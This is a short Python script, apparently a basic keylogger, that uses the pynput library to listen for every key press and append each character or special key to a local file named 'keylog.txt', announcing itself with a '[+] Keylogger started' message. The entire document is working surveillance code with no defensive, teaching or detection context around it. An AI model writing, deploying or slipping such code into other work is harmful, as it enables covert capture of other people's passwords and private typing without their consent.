from pynput import keyboard

# Define the log file
LOG_FILE = "keylog.txt"

# Function to handle key press events
def on_press(key):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(f"{key.char}\n")  # Normal keys
    except AttributeError:
        with open(LOG_FILE, "a") as f:
            f.write(f"{key}\n")  # Special keys (e.g., Shift, Ctrl)

# Start listening for key presses
with keyboard.Listener(on_press=on_press) as listener:
    print("[+] Keylogger started. Press Ctrl+C to stop.")
    listener.join()
    